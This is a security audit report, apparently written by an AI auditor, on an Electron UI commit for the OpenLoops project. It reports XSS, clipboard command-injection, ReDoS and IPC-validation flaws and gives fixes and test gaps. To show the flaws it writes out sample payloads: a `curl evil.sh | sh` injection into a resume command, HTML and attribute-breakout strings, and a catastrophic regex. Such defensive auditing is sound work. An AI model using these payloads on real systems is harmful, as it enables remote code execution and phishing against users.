# OpenLoops — Phase 2 Blind Audit (GLM-5.2)

**Scope:** commit `615d1df` ("feat: phase 2 electron board UI") delta only.
**Files audited:** `src/ui/{main,preload,ipc-channels}.ts`, `src/ui/renderer/{app.js,index.html,styles.css}`, `src/engine/{classifier,brief,loop-state,schema}.ts`, `src/types.ts`, `src/config.ts`, and their tests under `tests/engine/`.
**Auditor:** independent, source-only (no prior P2 logs read).
**Method:** every line of the delta read; threats traced from untrusted source (session transcripts on disk → indexer → DB → IPC → renderer DOM / clipboard / shell).

---

## Threat model summary (why these matter)

The data rendered and interpolated throughout this delta is **not** trusted:

- `session.sessionId`, `session.projectPath`, `session.goalSeed`, `todo.content` all originate from **parsed transcript files on disk** (`~/.claude/projects`, `~/.codex/sessions`, opencode SQLite). A shared, synced, or compromised transcript is a realistic attacker-controlled input. None of these are validated to a safe charset at index time.
- The renderer runs in Electron with `contextIsolation:true`, `nodeIntegration:false`, and a CSP of `default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'`. The CSP blocks inline `<script>` and inline event handlers, but **does not** block markup injection (`<form>`/`<a>` phishing, DOM clobbering of `getElementById` globals, CSS injection via `style-src 'unsafe-inline'`). Any future CSP relaxation or inline-handler context turns these into full XSS, and XSS here reaches `window.openloops` (read all sessions, `openExternal` to exfil). So the XSS findings below are real defense-in-depth failures, not theoretical.

---

## Severity ranking

| # | Sev | Area | File:line | One-line |
|---|-----|------|-----------|----------|
| 1 | HIGH | XSS | `src/ui/renderer/app.js:395` | Untrusted `session.projectPath` rendered raw into `innerHTML` (text context). |
| 2 | HIGH | XSS | `src/ui/renderer/app.js:382,444-459,464-469,530,600` | Untrusted `sessionId` interpolated unescaped into HTML attributes → attribute breakout. `escapeHtml` does **not** escape quotes, so even wrapping won't fix. |
| 3 | HIGH | Cmd injection | `src/engine/brief.ts:56,63,70,147` | `sessionId`/`projectPath` flow unquoted into a clipboard-bound `cd … && <cmd>` string. Copy→paste→run = arbitrary shell. Also breaks on **spaces** in legitimate paths. |
| 4 | HIGH | Correctness | `src/ui/main.ts:410` | `loadClassifierConfig()` is dead in the UI path; `classifier.json` is silently ignored. The advertised "user-editable patterns" feature does not work in the Electron app. |
| 5 | MED | ReDoS / DoS | `src/engine/classifier.ts:40-42` | `new RegExp(entry.pattern,'i')` compiled per session×pattern, no try/catch. Invalid user regex kills the classifier; crafted regex + untrusted `goalSeed` hangs the indexer. |
| 6 | MED | CRUD gap | `src/engine/schema.ts:274-291`, `src/engine/orphan.ts`, `src/ui/renderer/app.js:340` | No snooze-expiry logic anywhere; `snoozed` is permanent until manual reopen. Orphan list ignores `snoozed`/`parked`/`urgent`. |
| 7 | MED | IPC hygiene | `src/ui/main.ts:261-415,361-364` | No input validation on `LOOP_STATE_SET` (`tool as AgentTool` / `state as LoopStateValue` casts); no `event.senderFrame`/frame verification on any handler. DB CHECK is the only backstop. |
| 8 | LOW | Hardening | `src/ui/main.ts:162` | `sandbox:false` is unnecessary — preload uses only `contextBridge`/`ipcRenderer` (sandbox-safe). |
| 9 | LOW | Correctness | `src/ui/renderer/app.js:543,634` | `key.split(':')` re-parses a composite key; brittle if any `sessionId` ever contains `:`. |
| 10 | LOW | Lifecycle/perf | `src/ui/main.ts:393`; tray never destroyed; `loadData` double-fetches sessions. | Brief generation full-scans all sessions on every expand; tray leak; redundant classifier vs session fetch. |
| 11 | INFO | Schema | `src/engine/schema.ts:110-132` | v2→v3 migration is correct & idempotent; v0/v1 path is destructive (documented). No downgrade hazard (additive). |

---

## Detailed findings

### 1. HIGH — XSS: untrusted `projectPath` rendered raw (text context)
**File:** `src/ui/renderer/app.js:395`
```js
<span class="meta-item">${session.projectPath}</span>
```
`session.projectPath` comes straight from parsed transcript metadata. It is interpolated into a template string that is assigned via `innerHTML` (see `renderSessionCard` → `list.innerHTML = ...`). No `escapeHtml`. A transcript whose project path contains `<img src=x onerror=…>` (script exec blocked by CSP) or `<form action=https://attacker><input name=token>…` / DOM-clobbering `id`s (not blocked) injects arbitrary markup.

**Fix:**
```js
<span class="meta-item">${escapeHtml(session.projectPath)}</span>
```
Note: `renderBriefPanel` already escapes `brief.projectPath` at `app.js:595` — this card site was simply missed. Make it consistent.

---

### 2. HIGH — XSS: `sessionId` interpolated unescaped into HTML attributes (attribute breakout)
**Files:** `src/ui/renderer/app.js:382` (and `444,447,450,453,456,459,464-469,530,600`)
```js
<div class="session-card…" data-key="${key}" data-tool="${session.tool}" data-session-id="${session.sessionId}" id="detail-${key.replace(':', '-')}">
…
<button class="action-btn …" data-action="urgent" data-key="${key}">…</button>
…
<button class="copy-brief-btn" data-brief-key="${brief.tool}:${brief.sessionId}">
```
`key = session.tool + ':' + session.sessionId`. `session.tool` is CHECK-constrained (safe), but **`session.sessionId` is untrusted** and is dropped raw into double-quoted attributes. A `sessionId` of `x" tabindex="1" autofocus " onfocus="…` (inline handler blocked by CSP) or `x" style="position:fixed;top:0;left:0;width:100%;height:100%;z-index:9999" ` (CSS injection, **not** blocked — `style-src 'unsafe-inline'`) breaks out of the attribute and injects arbitrary attributes/styles.

**Critical subtlety — the existing `escapeHtml` will NOT fix this.** Verified empirically: `escapeHtml` uses `div.textContent = str; return div.innerHTML`, which escapes only `<` `>` `&`. It does **not** escape `"` or `'`, so it is unsafe in any attribute context.

**Fix:** add a dedicated attribute escaper and use it on every attribute interpolation of untrusted data:
```js
function escapeAttr(s){
  if (s==null) return '';
  return String(s).replace(/[&<>"'`=/]/g, c =>
    ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;','`':'&#96;','=':'&#61;','/':'&#47;'}[c]));
}
```
Then `data-key="${escapeAttr(key)}"`, `data-session-id="${escapeAttr(session.sessionId)}"`, `id="detail-${escapeAttr(key.replace(':', '-'))}"`, etc. (Or, preferred: stop putting untrusted data into attributes at all — derive `key` from a sequential index captured at render time and looked up from the `sessions` array, so attributes only ever hold integers.)

---

### 3. HIGH — Command injection in clipboard-bound resume command
**File:** `src/engine/brief.ts:56,63,70,147`
```ts
command: `claude --resume ${session.sessionId}`,        // line 56
command: `codex resume ${session.sessionId}`,           // line 63
command: `opencode ${session.projectPath}`,             // line 70
…
lines.push(`cd ${cmd.workingDir} && ${cmd.command}`);    // line 147
```
`briefText` is the documented "copyable markdown" surfaced behind the **Copy Brief** button (`app.js:616` → `navigator.clipboard.writeText(brief.briefText)`). `sessionId` and `projectPath` are untrusted and are interpolated into a shell-ready line **unquoted**.

Concrete attack (requires only a crafted transcript on disk, e.g. a shared/synced session):
- `projectPath = "/safe; curl evil.sh | sh #"` → emitted line: `cd /safe; curl evil.sh | sh # && claude --resume …`
- `sessionId = "x || curl evil.sh ||"` → `… --resume x || curl evil.sh ||`

User clicks **Copy Brief**, pastes into a terminal to resume (the documented workflow), arbitrary shell runs.

**Bonus correctness bug, same root cause:** a perfectly benign `projectPath` containing a space (`/home/user/my project`) yields `cd /home/user/my project && …`, which `cd` rejects → the resume command is unusable for any path with spaces.

**Fix:** shell-quote every untrusted interpolation. Minimal, dependency-free:
```ts
function shSingle(s: string): string {
  // POSIX-safe single-quote: wrap in '...', escape embedded ' as '\''
  return `'${String(s).replace(/'/g, `'\\''`)}'`;
}
// line 56
command: `claude --resume ${shSingle(session.sessionId)}`,
// line 63
command: `codex resume ${shSingle(session.sessionId)}`,
// line 70
command: `opencode ${shSingle(session.projectPath)}`,
// line 147
lines.push(`cd ${shSingle(cmd.workingDir)} && ${cmd.command}`);
```
(If `cmd.command` must stay a pre-built string, at least quote the cwd it is concatenated with; and consider validating `sessionId` against `^[A-Za-z0-9_-]+$` at index time as defense in depth.)

Note the UI render path (`app.js:581`) already `escapeHtml`s these for display, so display is safe — the vulnerability is specifically the **plaintext `briefText`** that reaches the clipboard/terminal.

---

### 4. HIGH — User classifier config never loaded in the Electron UI
**File:** `src/ui/main.ts:410`
```ts
ipcMain.handle(IPC_CHANNELS.CLASSIFIER_SPLIT, async (_event, range) => {
  …
  return classifySessions(sessions);   // ← no config arg
});
```
`classifySessions` defaults to `DEFAULT_CLASSIFIER_CONFIG` when no config is passed (`classifier.ts:38`). `loadClassifierConfig()` (which reads `~/.config/openloops/classifier.json` and merges user patterns) is **exported and unit-tested, but never called anywhere in `src/ui/`** (verified: the only callers are `tests/engine/classifier.test.ts`). The commit message advertises "user-editable patterns" — that is silently non-functional in the shipped board UI. `tests/engine/classifier.test.ts:254` passes but tests a code path the app never reaches.

**Fix:**
```ts
import { classifySessions, loadClassifierConfig } from '../engine/classifier.js';
…
return classifySessions(sessions, loadClassifierConfig());
```
(Cache the loaded config once at startup rather than per-call to avoid re-reading the JSON on every query; invalidate on an explicit refresh.)

---

### 5. MED — ReDoS and unhandled throw in classifier
**File:** `src/engine/classifier.ts:39-42`
```ts
for (const entry of patterns) {
  const regex = new RegExp(entry.pattern, 'i');   // throws on invalid user regex
  if (regex.test(goalSeed)) return true;           // catastrophic backtracking risk
}
```
Two distinct failure modes:
- **Invalid regex** (user typo in `classifier.json`, e.g. trailing `\` or unbalanced `(`): `new RegExp` throws `SyntaxError`. There is no `try/catch` in `isAutomatedSession`, so `classifySessions` throws, the IPC handler (`main.ts:411-413`) rejects, and the **classifier is dead for every session** until the file is fixed. One bad pattern poisons all classification.
- **ReDoS**: the patterns are user-editable and applied to an **untrusted** `goalSeed`. A pattern like `(a+)+$` combined with a crafted transcript goal seed pinions the regex engine for seconds-to-minutes. `regex.test` runs on the **main process** (indexer/UI thread) → UI freeze.

Also a perf note: the regex is recompiled once per session per pattern (N×P compilations per render). Compile once.

**Fix:** compile once at config-load time, validate, and wrap in a timeout/backstop:
```ts
function compilePatterns(cfg: ClassifierConfig){
  const out: {re: RegExp; label: string}[] = [];
  for (const e of cfg.automatedPatterns){
    try { out.push({ re: new RegExp(e.pattern, 'i'), label: e.label }); }
    catch(err){ console.error(`[classifier] skipping invalid pattern "${e.pattern}":`, err); }
  }
  return out;
}
```
For ReDoS specifically: run `regex.test` in a guarded context (e.g. a length cap on `goalSeed` — already partially handled by `goalSeedMaxLength:500`, confirm it's enforced at index time — and/or a regex lint rejecting nested quantifiers). At minimum, document that user patterns are a trust boundary and add a `safeRegex`-style guard.

---

### 6. MED — No snooze expiry; orphan list ignores most states
**Files:** `src/engine/schema.ts:274-291` (stores `snooze_until` but no transition), `src/engine/orphan.ts` (never reads `loop_states`), `src/ui/renderer/app.js:340`
```js
const filterActive = (list) => list.filter(o => {
  const state = loopStates[key];
  return !state || (state.state !== 'resolved' && state.state !== 'dismissed');
});
```
- **No expiry:** `setLoopState(db, tool, sid, 'snoozed', '2026-…')` writes `snooze_until`, but nothing — not `detectOrphans`, not `querySessions`, not the renderer — ever compares `snooze_until` to `now` to flip `snoozed` back to `open`. A snoozed loop stays snoozed forever (until the user manually reopens it). The `snoozeUntil` column is dead data. This directly defeats the feature's purpose.
- **Orphan display:** the filter only hides `resolved`/`dismissed`. A `snoozed` (or `parked`/`urgent`) orphan still appears in the ranked orphan list, which is at minimum confusing and arguably wrong for snooze.

**Fix:**
- Add an expiry pass in the read path. Cheapest: in `getLoopState`/`getLoopStatesBulk`, if `state === 'snoozed' && snooze_until != null && Date.parse(snooze_until) <= Date.now()`, return `state: 'open'` (and optionally persist the flip in a background tick). Apply the same normalization before the renderer decides visibility.
- Extend `filterActive` to also hide `snoozed` while the snooze window is active (and treat `parked` per product intent).
- Add tests for expiry (see Test Gaps).

---

### 7. MED — Missing IPC input validation + no sender verification
**File:** `src/ui/main.ts:361-369` (and the handler block `261-415`)
```ts
ipcMain.handle(IPC_CHANNELS.LOOP_STATE_SET, async (_event, tool: string, sessionId: string, state: string, snoozeUntil?: string) => {
  …
  setLoopState(db, tool as AgentTool, sessionId, state as LoopStateValue, snoozeUntil);
});
```
- `tool` and `state` are received as `string` from across the trust boundary and cast to union types with `as`. The only real guard is the SQLite `CHECK` constraint; an invalid value surfaces to the renderer as an opaque SQLite exception (poor UX, and the error string can leak schema internals). `notes` is dropped entirely (the preload/IPC surface has no `notes` arg), so `setLoopState`'s `notes` param is unreachable from the UI.
- None of the `ipcMain.handle`/`ipcMain.on` handlers verify `event.senderFrame` / `senderFrame.url`. Today there is one `BrowserWindow` and no `<webview>`/remote content, so reachability == the preload bridge. That makes this **defense in depth**, not a live hole — but it is one accidental `webview`/`loadURL` away from being a live hole, and there is no `webContents` navigation allow-list either.

**Fix:**
```ts
const VALID_TOOLS = new Set(['claude','codex','opencode']);
const VALID_STATES = new Set(['open','urgent','parked','snoozed','resolved','dismissed']);
function assertTool(v): asserts v is AgentTool  { if(!VALID_TOOLS.has(v))   throw new Error('Invalid tool'); }
function assertState(v): asserts v is LoopStateValue { if(!VALID_STATES.has(v)) throw new Error('Invalid state'); }
```
Call before `setLoopState`. Optionally gate every handler on `event.senderFrame.url === 'file://'` (or the loaded app origin). Reject anything else.

---

### 8. LOW — `sandbox:false` is unnecessary
**File:** `src/ui/main.ts:159-164`
```ts
webPreferences: {
  contextIsolation: true,
  nodeIntegration: false,
  sandbox: false,                 // ← preload needs no Node
  preload: path.join(__dirname, 'preload.js'),
}
```
The preload imports only `contextBridge`, `ipcRenderer` (both available to sandboxed preloads) and the pure-constants module `./ipc-channels.js`. All `../types.js` imports are type-only (erased). Nothing in `preload.ts` requires unsandboxed Node. `sandbox:false` widens the renderer-process blast radius for no benefit.

**Fix:** set `sandbox: true`. (If a future preload genuinely needs fs/db, do that work in main and expose via IPC instead of un-sandboxing.)

---

### 9. LOW — Brittle composite-key re-parse
**File:** `src/ui/renderer/app.js:543,634`
```js
const [tool, sessionId] = key.split(':');   // key === `${tool}:${sessionId}`
```
If any `sessionId` ever contains `:`, the destructure silently truncates it and the subsequent `setLoopState`/`generateBrief` call targets the wrong (or no) session. Today claude/codex use UUIDs and opencode uses integer ids (`src/adapters/opencode.ts:101` → `s.id`), so it is safe in practice — but the encoding is ambiguous and there is no test guarding it.

**Fix:** carry `(tool, sessionId)` as a pair on the element (e.g. `data-tool` + `data-session-id`, both attribute-escaped per finding #2) and read both back, instead of packing into one string and splitting.

---

### 10. LOW — Lifecycle / perf
- `src/ui/main.ts:393` — `BRIEF_GENERATE` calls `querySessions(db, {}, config)` (loads **all** sessions + all their todos) and then `.find()`s one. On a large DB this is O(DB) per card expand. Add a `getSession(db, tool, sessionId)` that selects a single row.
- `loadData` (`app.js:224`) issues `querySessions` **and** `classifySessions` (which itself calls `querySessions`) on every refresh — sessions are fetched and classified twice every 30s and on every indexer event. Have the main process return both buckets from one query, or reuse the already-fetched `sessionsResult` and classify client-side via the same `isAutomatedSession`.
- `tray` is never `tray.destroy()`-ed (`main.ts:461` `will-quit` closes the indexer but leaves the tray; Electron usually reaps it on quit, but explicit destroy is correct).
- `reindexInterval` is cleared in `will-quit` — good. The renderer's `setInterval(loadData, 30000)` (`app.js:47`) has no teardown; harmless on window close but worth pairing with an `unmount`.

---

### 11. INFO — Schema migration v2 → v3 is correct
**File:** `src/engine/schema.ts:110-132`
- The additive branch (`currentVersion >= 2`) creates `loop_states` with `IF NOT EXISTS` then bumps `schema_meta`. Idempotent if interrupted between the two.
- v2 already contained `todo_snapshot_ts` on `sessions` (verified against `df7b89b:src/engine/schema.ts`), so the v3 migration correctly adds **only** `loop_states` — no missing-column hazard. `tests/engine/loop-state.test.ts:235` covers the v2→v3 data-preservation case well.
- The `else` (v0/v1) branch is intentionally destructive (drops sessions/todos/indexer_progress). Documented, acceptable.
- Downgrade safety: a v3 DB opened by v2 code sees `version=3 > 2`, runs no migration, and simply ignores `loop_states`. Additive and backward-compatible. No finding.
- Minor: migrations are not wrapped in a transaction; not exploitable here because the statements are individually idempotent, but a transaction would be cleaner.

---

## Test gaps (new phase-2 code)

The entire **UI layer has zero tests** — `src/ui/main.ts`, `src/ui/preload.ts`, `src/ui/ipc-channels.ts`, `src/ui/renderer/app.js` have no corresponding test files. The engine tests are solid but miss the security edges:

1. **No XSS sink tests** — no DOM assertion that `projectPath` / `sessionId` are escaped at `app.js:395,382,444-469,600`. (Would have caught findings #1 and #2.) Add a render test feeding `<img src=x onerror=alert(1)>` and `x" style="x` and asserting no raw `<`/`"` survives in the output HTML.
2. **No brief injection/spaces tests** — `tests/engine/brief.test.ts` never exercises a `sessionId`/`projectPath` containing `;`, `|`, backticks, quotes, **or spaces**. (Would have caught finding #3 + the spaces correctness bug.) Add cases asserting the emitted `briefText` is shell-safe (e.g. payload cannot break out of the `cd … && …` line).
3. **No invalid-regex test** for `isAutomatedSession`/`loadClassifierConfig` — assert a malformed `classifier.json` pattern is skipped, not fatal (finding #5).
4. **No snooze-expiry test** — because the logic is absent (finding #6). Add once implemented: set `snoozed` with `snooze_until` in the past, advance clock, assert it reads back as `open`.
5. **No test that the IPC classify path loads user config** — `loadClassifierConfig` is tested in isolation but its wiring into `main.ts` is not (finding #4). An integration test asserting user patterns affect the `CLASSIFIER_SPLIT` result would catch the dead-code bug.
6. **No bulk-edge test** for `getLoopStatesBulk` at the 500-key batch boundary or with duplicate keys.
7. **No IPC input-validation test** — invalid `tool`/`state` to `LOOP_STATE_SET` should return a clean 4xx-style error, not a SQLite `CHECK constraint failed` message (finding #7).
8. **No `notes` round-trip via the UI surface** — `setLoopState`'s `notes` param is unreachable from preload/IPC; either wire it or drop it.

---

## Verified safe (explicit non-findings)

- **SQL injection in date-range queries** — `src/engine/query.ts:40-54` uses named bind params (`@from`/`@to`); renderer-supplied `range` is never string-interpolated. Safe.
- **SQL injection in loop-state CRUD** — `schema.ts:266,282-290,299-308,324-331` all use parameterized statements (`?` / named / dynamic-but-parameterized `IN (...)` and `(tool=? AND session_id=?)`). Safe.
- **`openExternal` protocol allow-list** — `main.ts:261-271` parses with `new URL` and restricts to `http:`/`https:` before `shell.openExternal`. Correct. (Minor: validate `typeof url === 'string'` before `new URL` to give a clean reject for non-string renderer input.)
- **CSP** — `index.html:6` sets `script-src 'self'`; blocks inline `<script>`/event handlers. This is what currently bounds the XSS impact in findings #1/#2; do not loosen `script-src`, and tighten `style-src` (drop `'unsafe-inline'`) once CSS is moved to classes/`<style>` from `self`.
- **contextIsolation / nodeIntegration** — correctly `true` / `false`.
- **`foreign_keys = ON`** — FK on `loop_states(tool, session_id) → sessions` is enforced (`tests/engine/loop-state.test.ts:224` confirms insert for a non-existent session is rejected).

---

## Recommended fix order

1. Findings **#3** (shell-quote in `brief.ts`) and **#1/#2** (attribute + text escaping in `app.js`, with a real `escapeAttr`) — direct untrusted-data → execution paths.
2. Finding **#4** — one-line wiring of `loadClassifierConfig()`; restores an advertised feature.
3. Findings **#5** and **#6** — robustness/correctness of classifier + snooze.
4. Findings **#7–#10** — hardening + perf + lifecycle.
5. Backfill the test gaps (esp. XSS + brief-injection) so regressions are caught.

END OF LINE.
